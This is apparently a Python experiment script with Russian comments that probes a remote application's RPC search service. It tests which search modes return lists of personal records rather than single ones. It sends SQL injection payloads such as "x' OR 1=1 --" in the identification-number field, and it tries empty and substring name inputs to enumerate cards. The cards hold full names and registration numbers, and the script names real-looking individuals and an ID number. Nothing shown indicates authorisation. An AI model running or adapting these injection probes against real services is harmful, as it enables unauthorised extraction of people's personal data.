"""Эксперимент: другие режимы поиска приложения и второй слот инъекции.

У приложения есть три режима (mode/doctype в хвосте кадра) и три текстовых
слота DTO: идентификационный номер, ФИО, реквизит (УНП или № документа).
Проверяем:

  * отдаёт ли какой-то режим СПИСОК карточек, а не одну;
  * является ли слот «идентификационный номер» вторым местом инъекции;
  * как приложение ведёт себя с пустым ФИО и с подстрокой вместо ФИО.

Запуск:
    python3 tools/grp/exp_modes.py
"""
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, session_request  # noqa: E402

UNP = '100870774'
NAME = 'Готовко Ева Алексеевна'
NAME2 = 'Гукова Татьяна Эдуардовна'


def call(ident, fio, unp, mode, doctype, timeout=60):
    frame = build_frame_v(ident=ident, fio=fio, unp=unp, doc=unp, mode=mode, doctype=doctype)
    st, data, elapsed = session_request(frame, timeout=timeout)
    text = data.decode('utf-8', 'replace')
    cards = re.findall(r'"([А-ЯЁ][а-яё]+(?: [А-ЯЁ][а-яё]+)+)","(\d{9})"', text)
    msg = ''
    m = re.search(r'message="([^"]*)"', text)
    if m:
        msg = m.group(1)
    return st, len(data), elapsed, cards, msg, text


def show(label, **kw):
    st, n, elapsed, cards, msg, text = call(**kw)
    print('  %-46s %4d B %.2fs карточек=%d %s'
          % (label, n, elapsed, len(cards), cards if cards else (msg[:52] if msg else '')))
    return text


def main():
    print('== режимы поиска (эталон: верные УНП+ФИО) ==')
    show('mode=10 doctype=12 (УНП+ФИО)', ident='', fio=NAME, unp=UNP, mode=10, doctype=12)
    show('mode=12 doctype=12 (идент+ФИО)', ident='', fio=NAME, unp=UNP, mode=12, doctype=12)
    show('mode=12 doctype=10 (документ+ФИО)', ident='', fio=NAME, unp=UNP, mode=12, doctype=10)

    print()
    print('== слот идентификационного номера как инъекция ==')
    show('mode=12, ident=инъекция 1=1, ФИО точно',
         ident="x' OR 1=1 --", fio=NAME, unp='', mode=12, doctype=12)
    show('mode=12, ident=инъекция по UNP, ФИО точно',
         ident="x' OR (UNP='%s') --" % UNP, fio=NAME, unp='', mode=12, doctype=12)

    print()
    print('== список вместо одной карточки ==')
    show('mode=10, ФИО=подстрока "Ева"', ident='', fio='Ева', unp=UNP, mode=10, doctype=12)
    show('mode=10, ФИО=пусто, УНП верный', ident='', fio='', unp=UNP, mode=10, doctype=12)
    show('mode=10, ФИО=пробел, УНП верный', ident='', fio=' ', unp=UNP, mode=10, doctype=12)
    show('mode=12, ident=пусто, ФИО=подстрока', ident='', fio='Ева', unp=UNP, mode=12, doctype=12)
    show('mode=12, ident=пусто, ФИО=пусто', ident='', fio='', unp=UNP, mode=12, doctype=12)

    print()
    print('== полный ответ: mode=12 с идентификационным номером ==')
    text = show('mode=12 doctype=12 ident=4270138B022PB8', ident='4270138B022PB8',
                fio=NAME, unp='', mode=12, doctype=12)
    print('  ' + text[:400])


if __name__ == '__main__':
    main()
